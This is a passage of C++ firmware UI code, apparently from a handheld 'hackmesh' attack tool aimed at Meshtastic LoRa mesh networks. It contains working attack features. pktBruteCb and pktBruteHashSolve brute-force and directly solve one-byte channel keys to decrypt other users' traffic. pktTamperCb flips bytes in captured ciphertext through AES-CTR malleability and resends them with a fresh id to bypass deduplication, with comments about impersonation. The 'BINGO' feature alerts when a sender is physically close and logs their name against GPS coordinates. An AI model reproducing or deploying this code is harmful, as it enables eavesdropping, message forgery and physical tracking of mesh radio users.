    nk = hackmesh_Key_init_zero;
    nk.id = nid;
    snprintf(nk.name, sizeof(nk.name), "1B %s", b64);
    nk.psk.size = 1;
    nk.psk.bytes[0] = k;
    postCmd(CMD_SET_KEYS, hackmesh_Keys_fields, ks);  // persists on the loop task
  }
  pktRefresh();  // in-place: now decodes with the found key
}
// The header hash byte is xorHash(name) ^ xorHash(key), and an index PSK is
// the default key with last byte += idx-1 — so the index SOLVES DIRECTLY from
// the hash byte + a known channel name (docs/channel-hash.md). One decrypt to
// verify per candidate name. Returns the index (1..255) or 0.
static int pktBruteHashSolve(uint32_t from, uint32_t id, size_t elen) {
  uint8_t dk[32];
  meshExpandKey(nullptr, 0, dk);  // empty -> the 16-byte defaultpsk
  uint8_t xk0 = 0;                // xorHash(defaultpsk[0..14]); byte 15 varies with idx
  for (int i = 0; i < 15; i++) xk0 ^= dk[i];
  const char *names[17];
  int nn = 0;
  names[nn++] = "LongFast";
  for (int i = 0; i < (int)g_chans.channels_count && nn < 17; i++)
    if (g_chans.channels[i].name[0]) names[nn++] = g_chans.channels[i].name;
  for (int ni = 0; ni < nn; ni++) {
    uint8_t xn = 0;
    for (const char *p = names[ni]; *p; p++) xn ^= (uint8_t)*p;
    // hash = xn ^ xk0 ^ (dk[15] + idx - 1)  =>  idx = hash ^ xn ^ xk0 - dk[15] + 1
    int k = ((int)(s_pktWork.pi.bytes[13] ^ xn ^ xk0) - (int)dk[15] + 1) & 0xff;
    if (k < 1 || k > 255) continue;
    uint8_t raw[1] = {(uint8_t)k};
    uint8_t key[32];
    size_t klen = meshExpandKey(raw, 1, key);
    uint8_t dec[256];
    meshCrypt(key, klen, id, from, s_pktWork.pi.bytes + 16, dec, elen);
    meshtastic_Data d;
    if (meshDataDecode(dec, elen, &d) && d.portnum > meshtastic_PortNum_UNKNOWN_APP &&
        d.portnum < 128)
      return k;
  }
  return 0;
}
// Sweep all 255 one-byte PSKs (Meshtastic key index expanded into the default
// 16-byte key) against the snapshot; a hit = payload parses as Data with a
// known portnum. ~255 small AES-CTR decrypts - sub-second on the UI task.
static void pktBruteCb(lv_event_t *) {
  PktInfo *pi = &s_pktWork.pi;
  if (pi->len < 16) return;
  uint32_t from = rd32le(pi->bytes + 4), id = rd32le(pi->bytes + 8);
  size_t elen = pi->len - 16;
  int solved = pktBruteHashSolve(from, id, elen);  // instant for known names
  if (solved) { pktBruteFound(solved); return; }
  for (int k = 1; k <= 255; k++) {
    uint8_t raw[1] = {(uint8_t)k};
    uint8_t key[32];
    size_t klen = meshExpandKey(raw, 1, key);
    uint8_t dec[256];
    meshCrypt(key, klen, id, from, pi->bytes + 16, dec, elen);
    meshtastic_Data d;
    if (meshDataDecode(dec, elen, &d) && d.portnum > meshtastic_PortNum_UNKNOWN_APP &&
        d.portnum < 128) {  // standard apps live below 128 (private apps are 256+)
      pktBruteFound(k);
      return;
    }
  }
  screenNotify("no 1-byte key found", true);
}

// Decrypt the snapshot: armed brute key first, then the keyring (channel's own
// key by hash, default, every stored key). On a match, `d` holds the decoded
// Data and the return code is the s_pktKey value (-1/-3/>=0); -2 = no key.
static int pktDecode(meshtastic_Data *d, char *keyName, size_t knCap) {
  const uint8_t *b = s_pktWork.pi.bytes;
  uint16_t n = s_pktWork.pi.len;
  if (n <= 16) return -2;
  uint32_t from = rd32le(b + 4), id = rd32le(b + 8);
  size_t elen = n - 16;
  uint8_t dec[256];
  // A key only MATCHES when the plaintext parses as Data with a real portnum -
  // wrong-key garbage often "decodes" with every field unknown (portnum 0).
  if (s_pktBrute) {  // armed by the bruteforce button
    uint8_t raw[1] = {(uint8_t)s_pktBrute};
    uint8_t key[32];
    size_t klen = meshExpandKey(raw, 1, key);
    meshCrypt(key, klen, id, from, b + 16, dec, elen);
    if (meshDataDecode(dec, elen, d) && d->portnum != meshtastic_PortNum_UNKNOWN_APP) {
      char b64[8];
      b64encode(raw, 1, b64, sizeof(b64));  // base64, matching the key store / web UI
      snprintf(keyName, knCap, "1B %s", b64);
      return -3;
    }
  }
  // Keyring order: the channel's own key first (hash match), then default, then
  // every stored key. First one that yields a valid Data protobuf wins.
  int order[40]; int oc = 0;
  const int OMAX = (int)(sizeof(order) / sizeof(order[0]));
  for (int i = 0; i < (int)g_chans.channels_count && oc < OMAX; i++)
    if (g_chans.channels[i].hash == b[13])
      for (int k = 0; k < (int)g_keys.keys_count && oc < OMAX; k++)
        if (g_keys.keys[k].id == g_chans.channels[i].key_id) order[oc++] = k;
  if (oc < OMAX) order[oc++] = -1;  // default key
  for (int k = 0; k < (int)g_keys.keys_count && oc < OMAX; k++) order[oc++] = k;
  for (int oi = 0; oi < oc; oi++) {
    int k = order[oi];
    uint8_t key[32]; size_t klen;
    if (k < 0) { memcpy(key, meshDefaultKey(), 16); klen = 16; }
    else { klen = meshExpandKey(g_keys.keys[k].psk.bytes, g_keys.keys[k].psk.size, key); if (!klen) continue; }
    meshCrypt(key, klen, id, from, b + 16, dec, elen);
    if (meshDataDecode(dec, elen, d) && d->portnum != meshtastic_PortNum_UNKNOWN_APP) {
      strlcpy(keyName, k < 0 ? "default" : g_keys.keys[k].name, knCap);
      return k;
    }
  }
  return -2;
}


// Rebuild the breakdown inside s_pktBody (in place - page, action bar and Back
// stay put, so no whole-screen teardown flicker after a shuffle/bruteforce).
static void pktRefresh() {
  if (!s_pktBody) return;
  if (s_pktBar && lv_obj_get_child_cnt(s_pktBar))
    lv_group_focus_obj(lv_obj_get_child(s_pktBar, 0));  // focused rows die in the clean; the
                                                        // hBar itself is never in the group
  lv_obj_clean(s_pktBody);
  lv_obj_t *page_ = s_pktBody;
  const PktInfo *pi = &s_pktWork.pi;
  const uint8_t *b = pi->bytes;
  uint16_t n = pi->len;
  char v[160];

  // --- RF header (upstream MeshPacket header layout) ---
  fieldLabel(page_, "rf header");
  lv_obj_t *t = kvTable(page_);
  int r = 0;
  char nm[40];
  if (n >= 16) {
    uint32_t to = rd32le(b), from = rd32le(b + 4), id = rd32le(b + 8);
    if (to == 0xFFFFFFFFu) strlcpy(v, "broadcast (!ffffffff)", sizeof(v));
    else if (nodeDbName(to, nm, sizeof(nm))) snprintf(v, sizeof(v), "%s  !%08x", nm, (unsigned)to);
    else snprintf(v, sizeof(v), "!%08x", (unsigned)to);
    kvRow(t, r++, "to", v);
    if (nodeDbName(from, nm, sizeof(nm))) snprintf(v, sizeof(v), "%s  !%08x", nm, (unsigned)from);
    else snprintf(v, sizeof(v), "!%08x", (unsigned)from);
    kvRow(t, r++, "from", v);
    snprintf(v, sizeof(v), "0x%08x", (unsigned)id);
    kvRow(t, r++, "id", v);
    const char *chName = "";
    for (int i = 0; i < (int)g_chans.channels_count; i++)
      if (g_chans.channels[i].hash == b[13] && g_chans.channels[i].name[0]) { chName = g_chans.channels[i].name; break; }
    snprintf(v, sizeof(v), "0x%02x %s", b[13], chName);
    kvRow(t, r++, "channel", v);
    uint8_t fl = b[12];
    snprintf(v, sizeof(v), "%u / %u (used %u)", fl & 0x07, (fl >> 5) & 0x07, ((fl >> 5) & 0x07) - (fl & 0x07));
    kvRow(t, r++, "hop l/s", v);
    snprintf(v, sizeof(v), "%s %s", (fl >> 3) & 1 ? "yes" : "no", (fl >> 4) & 1 ? " mqtt" : "");
    kvRow(t, r++, "want_ack", v);
    snprintf(v, sizeof(v), "0x%02x / 0x%02x", b[14], b[15]);
    kvRow(t, r++, "nhop/relay", v);
  }
  snprintf(v, sizeof(v), "%u B   %d dBm   %.1f dB", n, pi->rssi, (double)pi->snr);
  kvRow(t, r++, "len/rssi/snr", v);

  // --- decrypted Data (upstream schema) ---
  meshtastic_Data d;
  char keyName[24] = "";
  s_pktKey = pktDecode(&d, keyName, sizeof(keyName));
  fieldLabel(page_, "data");
  if (s_pktKey == -2) {
    t = kvTable(page_);
    kvRow(t, 0, "payload", n > 16 ? "encrypted - no matching key (add it under Meshtastic settings > Keys, or try 1B)" : "(none)");
  } else {
    t = kvTable(page_);
    r = 0;
    kvRow(t, r++, "key", keyName);
    snprintf(v, sizeof(v), "%s (%u)", portName(d.portnum), (unsigned)d.portnum);
    kvRow(t, r++, "portnum", v);
    snprintf(v, sizeof(v), "%u B", (unsigned)d.payload.size);
    kvRow(t, r++, "payload", v);
    if (d.want_response) kvRow(t, r++, "want_resp", "true");
    if (d.dest) { snprintf(v, sizeof(v), "!%08x", (unsigned)d.dest); kvRow(t, r++, "dest", v); }
    if (d.source) { snprintf(v, sizeof(v), "!%08x", (unsigned)d.source); kvRow(t, r++, "source", v); }
    if (d.request_id) { snprintf(v, sizeof(v), "0x%08x", (unsigned)d.request_id); kvRow(t, r++, "request_id", v); }
    if (d.reply_id) { snprintf(v, sizeof(v), "0x%08x", (unsigned)d.reply_id); kvRow(t, r++, "reply_id", v); }
    if (d.emoji) { snprintf(v, sizeof(v), "%u", (unsigned)d.emoji); kvRow(t, r++, "emoji", v); }
    if (d.has_bitfield) { snprintf(v, sizeof(v), "%u", d.bitfield); kvRow(t, r++, "bitfield", v); }
  
    // --- payload, decoded by portnum with upstream types ---
    const uint8_t *pl = d.payload.bytes;
    size_t plLen = d.payload.size;
    if (plLen) {
      snprintf(v, sizeof(v), "payload (%s)", portName(d.portnum));
      fieldLabel(page_, v);
      if (d.portnum == meshtastic_PortNum_TEXT_MESSAGE_APP) {
        char txt[160]; size_t m = plLen < sizeof(txt) - 1 ? plLen : sizeof(txt) - 1;
        memcpy(txt, pl, m); txt[m] = 0;
        t = kvTable(page_);
        kvRow(t, 0, "text", txt);
      } else if (d.portnum == meshtastic_PortNum_NODEINFO_APP) {
        meshtastic_User u = meshtastic_User_init_zero;
        pb_istream_t us = pb_istream_from_buffer(pl, plLen);
        if (pb_decode(&us, meshtastic_User_fields, &u)) {
          t = kvTable(page_);
          r = 0;
          kvRow(t, r++, "id", u.id);
          kvRow(t, r++, "long_name", u.long_name);
          kvRow(t, r++, "short_name", u.short_name);
          snprintf(v, sizeof(v), "%u%s", (unsigned)u.hw_model, u.is_licensed ? "  (licensed/HAM)" : "");
          kvRow(t, r++, "hw_model", v);
          if (u.macaddr[0] || u.macaddr[1]) {
            snprintf(v, sizeof(v), "%02x:%02x:%02x:%02x:%02x:%02x", u.macaddr[0], u.macaddr[1],
                     u.macaddr[2], u.macaddr[3], u.macaddr[4], u.macaddr[5]);
            kvRow(t, r++, "macaddr", v);
          }
          kvRow(t, r++, "public_key", u.public_key.size ? "set" : "none");
                }
      } else if (d.portnum == meshtastic_PortNum_POSITION_APP) {
        meshtastic_Position ps = meshtastic_Position_init_zero;
        pb_istream_t pis = pb_istream_from_buffer(pl, plLen);
        if (pb_decode(&pis, meshtastic_Position_fields, &ps)) {
          t = kvTable(page_);
          r = 0;
          if (ps.has_latitude_i && ps.has_longitude_i) {
            snprintf(v, sizeof(v), "%.5f, %.5f", ps.latitude_i / 1e7, ps.longitude_i / 1e7);
            kvRow(t, r++, "lat, lon", v);
          }
          if (ps.has_altitude) { snprintf(v, sizeof(v), "%d m", (int)ps.altitude); kvRow(t, r++, "altitude", v); }
          if (ps.sats_in_view) { snprintf(v, sizeof(v), "%u", (unsigned)ps.sats_in_view); kvRow(t, r++, "sats", v); }
          if (ps.ground_speed) { snprintf(v, sizeof(v), "%u km/h", (unsigned)ps.ground_speed); kvRow(t, r++, "speed", v); }
          if (ps.time) { snprintf(v, sizeof(v), "%u", (unsigned)ps.time); kvRow(t, r++, "time", v); }
                }
      } else {  // other apps: payload bytes
        String ph;
        for (size_t i = 0; i < plLen && i < 48; i++) { char x[4]; snprintf(x, sizeof(x), "%02x ", pl[i]); ph += x; }
        if (plLen > 48) ph += "...";
        t = kvTable(page_);
        kvRow(t, 0, "bytes", ph.c_str());
      }
    }
  }

  // --- raw frame ---
  fieldLabel(page_, "raw");
  String hex;
  for (int i = 0; i < n && i < 64; i++) { char x[4]; snprintf(x, sizeof(x), "%02x ", b[i]); hex += x; }
  if (n > 64) hex += "...";
  infoRow(page_, hex.c_str());
}
static lv_obj_t *taPktTOff = nullptr, *taPktTHex = nullptr;  // packet-detail tamper fields
static void pktTamperKeyCb(lv_event_t *) {  // autofill: 32 random XOR bytes (pubkey corruption)
  char hx[65];
  for (int i = 0; i < 32; i++) snprintf(hx + i * 2, 3, "%02x", (unsigned)(esp_random() & 0xff));
  hx[64] = 0;
  lv_textarea_set_text(taPktTHex, hx);
}
static void pktTamperCb(lv_event_t *) {
  PktEntry w = s_pktWork;  // work on a copy of the snapshot
  int n = w.pi.len;
  if (n < 16) return;
  uint32_t ov;
  if (!parseNum(lv_textarea_get_text(taPktTOff), 10, &ov) || ov < 16 || ov >= (uint32_t)n) {
    screenNotify("bad XOR offset (16..len-1)", true);  // garbage offset -> silently untampered
    return;
  }
  int off = (int)ov;
  const char *hx = lv_textarea_get_text(taPktTHex);
  uint32_t id = esp_random();  // fresh id -> (from,id) dedup bypass on relays/recipients
  memcpy(w.pi.bytes + 8, &id, 4);
  // XOR hex pairs into the frame at off. CTR malleability: the victim's
  // decrypted plaintext flips at the same offsets — no channel key needed.
  int pairs = 0;
  for (int i = 0; ; i++) {
    while (*hx == ' ' || *hx == ':') hx++;
    if (!isxdigit((unsigned char)hx[0]) || !isxdigit((unsigned char)hx[1])) break;
    char b3[3] = {hx[0], hx[1], 0};
    unsigned b = strtoul(b3, nullptr, 16);
    if (off + i >= 16 && off + i < n) { w.pi.bytes[off + i] ^= b; pairs++; }  // never patch the header (except id above)
    hx += 2;
  }
  if (!pairs) { screenNotify("no XOR bytes applied - not sent", true); return; }
  controlPostBody(CMD_TX_FRAME, w.pi.bytes, w.pi.len);
  char t[48];
  snprintf(t, sizeof(t), "tampered packet queued (%d XOR @%d)", pairs, off);
  screenNotify(t, false);
  logf("tamper: TX %d B, id->0x%08x, xor@%d", n, (unsigned)id, off);
}
static void openPacket(PktEntry *e) {
  if (!e) return;
  s_pktWork = *e;  // SNAPSHOT - the ring slot is live and can be overwritten
  s_pktKey = -2;
  page = newPage("Packet");
  channelsGet(&g_chans);  // for channel-name lookup + keyring
  keysGet(&g_keys);
  char l[96];
  snprintf(l, sizeof(l), "%s  %u B  %d dBm", s_pktWork.dir == 2 ? "TX" : "RX",
           (unsigned)s_pktWork.pi.len, s_pktWork.pi.rssi);
  infoRow(page, l);
  s_pktBody = lv_obj_create(page);  // the breakdown (pktRefresh rebuilds in place)
  lv_obj_remove_style_all(s_pktBody);
  lv_obj_set_width(s_pktBody, LV_PCT(100));
  lv_obj_set_height(s_pktBody, LV_SIZE_CONTENT);
  lv_obj_set_flex_flow(s_pktBody, LV_FLEX_FLOW_COLUMN);
  lv_obj_set_style_pad_row(s_pktBody, 4, 0);
  lv_obj_clear_flag(s_pktBody, LV_OBJ_FLAG_SCROLLABLE);
  pktRefresh();
  // Actions - id shuffle (re-encrypts under the matched key), bruteforce 1-byte
  // PSKs, replay verbatim. Read-only otherwise.
  s_pktBar = hBar(page);
  lv_obj_t *sh = addBtn(s_pktBar, "\U0001F3B2 id", pktShuffleCb);
  lv_obj_set_width(sh, LV_SIZE_CONTENT);
  lv_obj_t *br = addBtn(s_pktBar, "\U0001F513 1B", pktBruteCb);
  lv_obj_set_width(br, LV_SIZE_CONTENT);
  lv_obj_t *tx = addBtn(s_pktBar, LV_SYMBOL_PLAY " TX", pktTxCb);
  lv_obj_set_width(tx, LV_SIZE_CONTENT);
  // Tamper - CTR malleability: XOR bytes into the captured (still-encrypted)
  // frame at a chosen offset and re-TX with a FRESH id (dedup bypass). No key
  // needed: the same offset in the victim's decrypted plaintext flips
  // identically. NodeInfo pubkey heuristic: offset = len-32 (key bytes are the
  // last field; len-34 if is_unmessagable trails). VERIFIED by roundtrip —
  // see docs/impersonate.md "Tampering WITHOUT keys".
  lv_obj_t *tbar = hBar(page);
  taPktTOff = lv_textarea_create(tbar);
  lv_textarea_set_one_line(taPktTOff, true);
  char offD[8];
  snprintf(offD, sizeof(offD), "%d", s_pktWork.pi.len > 32 ? s_pktWork.pi.len - 32 : 16);
  lv_textarea_set_text(taPktTOff, offD);
  lv_obj_set_width(taPktTOff, lv_pct(16));
  focusable(taPktTOff);
  taPktTHex = lv_textarea_create(tbar);
  lv_textarea_set_one_line(taPktTHex, true);
  lv_textarea_set_placeholder_text(taPktTHex, "xor hex");
  lv_obj_set_width(taPktTHex, lv_pct(52));
  focusable(taPktTHex);
  lv_obj_t *kf = addBtn(tbar, "\U0001F511", pktTamperKeyCb);  // autofill 32 random XOR bytes at len-34/36
  lv_obj_set_width(kf, LV_SIZE_CONTENT);
  lv_obj_t *tm = addBtn(tbar, LV_SYMBOL_PLAY, pktTamperCb);
  lv_obj_set_width(tm, LV_SIZE_CONTENT);
  addBack(page, pktBackCb);
  lv_group_focus_obj(lv_obj_get_child(page, 0));  // start at the top; wheel scrolls down
}
// Packets page: the packet ring, newest first; tap a row -> openPacket detail.
// Rebuilds are coalesced (s_pktsDirtyAt + 500 ms in screenService) - a busy mesh
// mustn't rebuild the page per frame.
static void pktInspectCb(lv_event_t *e) {
  int idx = (int)(intptr_t)lv_obj_get_user_data(lv_event_get_current_target(e));
  if (idx >= 0 && idx < PKT_RING) openPacket(&s_pkts[idx]);  // an armed brute key stays a session candidate
}
// Dump the whole packet-history ring to an SD flow file (HMC1 - replayable
// from the microSD page). Oldest-first in the file.
static void pktSaveAllCb(lv_event_t *) {
  if (!sdcapPresent()) { screenNotify("no SD card", true); return; }
  if (!s_pktCount) { screenNotify("no packets to save", true); return; }
  SdCapRec recs[PKT_RING];
  int n = 0;
  for (int i = s_pktCount - 1; i >= 0; i--) {
    PktEntry &e = s_pkts[(s_pktHead - 1 - i + 2 * PKT_RING) % PKT_RING];
    recs[n++] = { e.ms, e.dir, (int16_t)e.pi.rssi, e.pi.snr, e.pi.bytes, e.pi.len };
  }
  if (sdcapSaveRecords(recs, n)) {
    char t[64];
    snprintf(t, sizeof(t), "saved %d frames -> %s", n, sdcapLastFile());
    screenNotify(t, false);
  } else screenNotify("save failed", true);
}
// Channel-filter dropdown option index -> channel-hash byte (index 0 = "all").
static lv_obj_t *ddPktDir = nullptr, *ddPktChan = nullptr;
static uint8_t s_pktFChanHash[9];
static uint8_t s_pktFChanN = 0;

static void pktFilterCb(lv_event_t *e) {
  lv_obj_t *dd = lv_event_get_target(e);
  uint8_t sel = (uint8_t)lv_dropdown_get_selected(dd);
  if (dd == ddPktDir) s_pktFDir = sel;  // 0 all / 1 RX / 2 TX
  else if (dd == ddPktChan) s_pktFChan = (sel == 0 || sel >= s_pktFChanN) ? -1 : (int16_t)s_pktFChanHash[sel];
  // Rebuild now (not the 500 ms coalesce) so the filter feels instant.
  if (s_pktsActive) s_pktsDirtyAt = millis() > 600 ? millis() - 600 : 1;
}

// True if entry `idx` passes the active direction/channel filters.
static bool pktPassesFilter(int idx) {
  if (s_pktFDir && s_pkts[idx].dir != s_pktFDir) return false;
  if (s_pktFChan >= 0 && (s_pkts[idx].pi.len < 14 || s_pkts[idx].pi.bytes[13] != (uint8_t)s_pktFChan)) return false;
  return true;
}

static void openPkts(lv_event_t *) {
  s_rootFocus = 2;  // "Packets" in the root menu
  page = newPage("Packets");
  addBtn(page, LV_SYMBOL_SD_CARD " Save all to SD", pktSaveAllCb);
  s_pktsActive = true;  // set AFTER newPage (killPage clears it)

  // --- filters (direction + channel). Seeded from the static state so the
  // periodic rebuild keeps the user's selection. ---
  fieldLabel(page, "direction");
  ddPktDir = lv_dropdown_create(page);
  lv_dropdown_set_options(ddPktDir, "all\nRX\nTX");
  lv_dropdown_set_selected(ddPktDir, s_pktFDir);
  lv_obj_add_event_cb(ddPktDir, pktFilterCb, LV_EVENT_VALUE_CHANGED, NULL);
  fullWidth(ddPktDir);
  focusable(ddPktDir);

  fieldLabel(page, "channel");
  ddPktChan = lv_dropdown_create(page);
  { hackmesh_Channels chans; channelsGet(&chans);
    String co = "all"; s_pktFChanN = 1; s_pktFChanHash[0] = 0;
    uint8_t selIdx = 0;
    for (int i = 0; i < (int)chans.channels_count && s_pktFChanN < 9; i++) {
      char buf[40]; snprintf(buf, sizeof(buf), "%s 0x%02x", chans.channels[i].name, (unsigned)chans.channels[i].hash);
      co += "\n"; co += buf;
      if (s_pktFChan >= 0 && (uint8_t)chans.channels[i].hash == (uint8_t)s_pktFChan) selIdx = s_pktFChanN;
      s_pktFChanHash[s_pktFChanN++] = (uint8_t)chans.channels[i].hash;
    }
    lv_dropdown_set_options(ddPktChan, co.c_str());
    lv_dropdown_set_selected(ddPktChan, selIdx);
  }
  lv_obj_add_event_cb(ddPktChan, pktFilterCb, LV_EVENT_VALUE_CHANGED, NULL);
  fullWidth(ddPktChan);
  focusable(ddPktChan);

  int shown = 0;
  if (!s_pktCount) infoRow(page, "(no packets heard yet)");
  for (int i = 0; i < s_pktCount; i++) {  // newest first
    int idx = (s_pktHead - 1 - i + 2 * PKT_RING) % PKT_RING;
    if (!pktPassesFilter(idx)) continue;
    char l[96];
    if (s_pkts[idx].dups) snprintf(l, sizeof(l), "%s  x%u", s_pkts[idx].label, s_pkts[idx].dups + 1);
    else strlcpy(l, s_pkts[idx].label, sizeof(l));
    lv_obj_t *b = addBtn(page, l, pktInspectCb);
    lv_obj_set_user_data(b, (void *)(intptr_t)idx);
    shown++;
  }
  if (s_pktCount && !shown) infoRow(page, "(no packets match filter)");
  addBack(page, onBack);
  focusIdx(0);
}

// Fullscreen proximity alert - a very strong DIRECT packet means the sender is
// right here. Names come from the node DB; buzz the motor.
static void showBingo(uint32_t from, int rssi) {
  if (bingoOverlay) lv_obj_del(bingoOverlay);
  bingoOverlay = lv_obj_create(lv_layer_top());
  lv_obj_set_size(bingoOverlay, LV_PCT(100), LV_PCT(100));
  lv_obj_set_style_bg_color(bingoOverlay, lv_color_hex(0x50fa7b), 0);
  lv_obj_set_style_bg_opa(bingoOverlay, LV_OPA_COVER, 0);
  lv_obj_clear_flag(bingoOverlay, LV_OBJ_FLAG_SCROLLABLE);
  lv_obj_add_flag(bingoOverlay, LV_OBJ_FLAG_CLICKABLE);  // absorb taps: without this a
                                                       // touch hit-tests THROUGH and clicks
                                                       // the widget underneath (cf. lock screen)
  char name[48];
  if (!nodeDbName(from, name, sizeof(name))) snprintf(name, sizeof(name), "!%08x", (unsigned)from);
  // The emblem over the title, scaled to fit the short landscape screen; big
  // font (size 30, keeps Serbian glyphs in node names) - legible across a room.
  lv_obj_t *img = lv_img_create(bingoOverlay);
  lv_img_set_src(img, &hm_splash);
  lv_img_set_zoom(img, 102);  // 40% (80x64) - full 200x160 doesn't fit 222px tall
  lv_obj_align(img, LV_ALIGN_CENTER, 0, -68);
  lv_obj_t *title = lv_label_create(bingoOverlay);
  lv_label_set_text(title, "BINGO!");
  lv_obj_set_style_text_font(title, &hm_font_big, 0);
  lv_obj_set_style_text_color(title, lv_color_hex(0x282a36), 0);
  lv_obj_align(title, LV_ALIGN_CENTER, 0, -14);
  lv_obj_t *det = lv_label_create(bingoOverlay);
  char t[96];
  snprintf(t, sizeof(t), "are you\n%s?\n%d dBm", name, rssi);
  lv_label_set_text(det, t);
  lv_obj_set_style_text_font(det, &hm_font_big, 0);
  lv_obj_set_style_text_color(det, lv_color_hex(0x282a36), 0);
  lv_obj_set_style_text_align(det, LV_TEXT_ALIGN_CENTER, 0);
  lv_obj_align(det, LV_ALIGN_CENTER, 0, 58);
  bingoUntil = millis() + 6000;
  s_bingoShownMs = millis();  // start the dismiss grace period
  bingoDismiss = false;       // clear any dismiss latched before this alert
  s_wakeReq = true;           // a BINGO lights the screen even if it had slept (serviced by the UI task)
  powerHaptic();
}

void screenPush(unsigned char kind, const char *text, const unsigned char *raw,
                unsigned rawLen, int rssi, float snr, unsigned char dir) {
  if (!logList) return;
  // BINGO: strong + DIRECT (hop_limit == hop_start, not relayed) RF frame we RECEIVED.
  // Our own TX (dir==2) must never trigger it - the blast crafts hop 3/3 (looks direct).
  if (kind == 0 && dir != 2 && s_bingoOn && raw && rawLen > 12 &&
      (s_bingoAny || rssi >= s_bingoThresh)) {  // threshold optional
    uint8_t flags = raw[12];
    static uint32_t lastBingo = 0;
    if ((flags & 0x07) == ((flags >> 5) & 0x07) && millis() - lastBingo > 3000) {
      uint32_t from = rd32le(raw + 4);
      if (!bingoNodeCoolingDown(from, millis())) {  // skip if this node BINGO'd < 10 min ago
        lastBingo = millis();
        if (!s_locked) showBingo(from, rssi);  // locked: record (below) but no overlay (privacy)
        {  // BINGO history: RAM ring always, SD append when a card is present
          char nm[40], ev[120];
          if (!nodeDbName(from, nm, sizeof(nm))) snprintf(nm, sizeof(nm), "!%08x", (unsigned)from);
          GpsFix fx = gpsFix();  // where WE were when we heard them
          if (fx.valid)
            snprintf(ev, sizeof(ev), "%lu  %s  %d dBm  %.5f,%.5f",
                     (unsigned long)time(nullptr), nm, rssi, fx.lat, fx.lon);
          else
            snprintf(ev, sizeof(ev), "%lu  %s  %d dBm", (unsigned long)time(nullptr), nm, rssi);
          bingoHistAdd(ev);
          if (sdcapPresent()) sdcapLogEvent("/bingo.log", ev);
        }
      }
    }
  }
  if (kind == 0) {
    // RF frame -> the packet ring (raw bytes verbatim), shown on the Packets
    // page. The log page is logs-only.
    // Dedupe flooded copies: same (from,id) as a ring entry -> bump its counter
    // instead of filling the ring with relay noise.
    if (raw && rawLen >= 12) {
      uint32_t from = rd32le(raw + 4), id = rd32le(raw + 8);
      for (int i = 0; i < s_pktCount; i++) {
        PktEntry &e = s_pkts[i];
        if (e.pi.len && rd32le(e.pi.bytes + 4) == from && rd32le(e.pi.bytes + 8) == id) {
          e.dups++;
          if (s_pktsActive) s_pktsDirtyAt = millis();
          return;
        }
      }
    }
    PktEntry &e = s_pkts[s_pktHead];
    e.pi.rssi = rssi;
    e.pi.snr = snr;
    e.pi.len = rawLen < sizeof(e.pi.bytes) ? rawLen : sizeof(e.pi.bytes);
    if (raw && e.pi.len) memcpy(e.pi.bytes, raw, e.pi.len);
    e.dir = dir;
    e.ms = millis();
    e.dups = 0;
    snprintf(e.label, sizeof(e.label), "%s %s", dir == 2 ? "TX" : "RX", text);
    s_pktHead = (s_pktHead + 1) % PKT_RING;
    if (s_pktCount < PKT_RING) s_pktCount++;
    if (s_pktsActive) s_pktsDirtyAt = millis();  // coalesced rebuild (screenService)
    return;
  }
  String s = "L ";
  s += text;
  lv_obj_t *btn = lv_list_add_btn(logList, NULL, s.c_str());
  if (logActive) focusable(btn);  // scrollable via the wheel while viewing
  while (lv_obj_get_child_cnt(logList) > 61) lv_obj_del(lv_obj_get_child(logList, 1));  // child 0 = the header
  // Don't yank the view to the newest line while the user is focus-scrolling the
  // log (same guard as the chat/covert polls in screenService).
  lv_obj_t *foc = group ? lv_group_get_focused(group) : nullptr;
  if (!foc || lv_obj_get_parent(foc) != logList)
    lv_obj_scroll_to_view(lv_obj_get_child(logList, lv_obj_get_child_cnt(logList) - 1), LV_ANIM_OFF);
}

void screenSetStatus(const char *text, bool warn) {
  if (!statusLbl) return;
  lv_label_set_text(statusLbl, text);
  lv_obj_set_style_text_color(statusLbl, thm(warn ? C_DANGER : C_ACCENT2), 0);
}

// ---- toast: transient notification card on the top layer ----------------------
// Events like WiFi up/down used to be visible only in the log page; surface them
// as a bottom toast that auto-dismisses in screenService(). Newest event wins.
static lv_obj_t *s_toast = nullptr;
static uint32_t s_toastUntil = 0;
static void toastDismiss() {
  if (!s_toast) return;
  lv_obj_del_async(s_toast);  // may run inside the toast's own click event
  s_toast = nullptr;
  lv_obj_invalidate(lv_scr_act());
}
static void toastClickCb(lv_event_t *) { toastDismiss(); }  // tap = dismiss
void screenNotify(const char *text, bool warn) {
  s_wakeReq = true;       // a notification lights the screen (even locked: wake, no content)
  if (!titleLbl) return;  // screen not up yet (boot logs precede screenBegin)
  if (s_locked) return;   // locked: no message content on the lock screen
  if (s_toast) { lv_obj_del_async(s_toast); s_toast = nullptr; }
  s_toast = lv_obj_create(lv_layer_top());
  lv_obj_remove_style_all(s_toast);
  lv_obj_set_width(s_toast, lv_pct(92));
  lv_obj_set_height(s_toast, LV_SIZE_CONTENT);
  lv_obj_align(s_toast, LV_ALIGN_BOTTOM_MID, 0, -8);
  lv_obj_set_style_bg_color(s_toast, thm(C_BG), 0);
  lv_obj_set_style_bg_opa(s_toast, LV_OPA_COVER, 0);  // opaque - no bleed-through
  lv_obj_set_style_border_width(s_toast, 2, 0);
  lv_obj_set_style_border_color(s_toast, thm(warn ? C_DANGER : C_ACCENT), 0);
  lv_obj_set_style_radius(s_toast, 8, 0);
  lv_obj_set_style_pad_all(s_toast, 8, 0);
  lv_obj_clear_flag(s_toast, LV_OBJ_FLAG_SCROLLABLE);
  lv_obj_add_flag(s_toast, LV_OBJ_FLAG_CLICKABLE);  // tap dismisses (touch boards)
  lv_obj_add_event_cb(s_toast, toastClickCb, LV_EVENT_CLICKED, NULL);
  lv_obj_t *l = lv_label_create(s_toast);
  lv_label_set_long_mode(l, LV_LABEL_LONG_WRAP);
  lv_obj_set_width(l, lv_pct(100));
  lv_label_set_text(l, text);
  lv_obj_set_style_text_color(l, thm(C_FG), 0);
  s_toastUntil = millis() + 3500;
}

// ---- battery: icon by SoC + charge bolt + percentage ------------------------
static const char *battIcon(uint8_t soc) {
  if (soc >= 90) return LV_SYMBOL_BATTERY_FULL;
  if (soc >= 65) return LV_SYMBOL_BATTERY_3;
  if (soc >= 40) return LV_SYMBOL_BATTERY_2;
  if (soc >= 15) return LV_SYMBOL_BATTERY_1;
  return LV_SYMBOL_BATTERY_EMPTY;
}
static void updateBattery() {
  if (!battLbl) return;
  Power p = powerRead();
  if (!p.present) {
    lv_label_set_text(battLbl, "");  // no gauge on this board -> hide
    return;
  }
  // red under 15% (unless charging), else green.
  lv_obj_set_style_text_color(
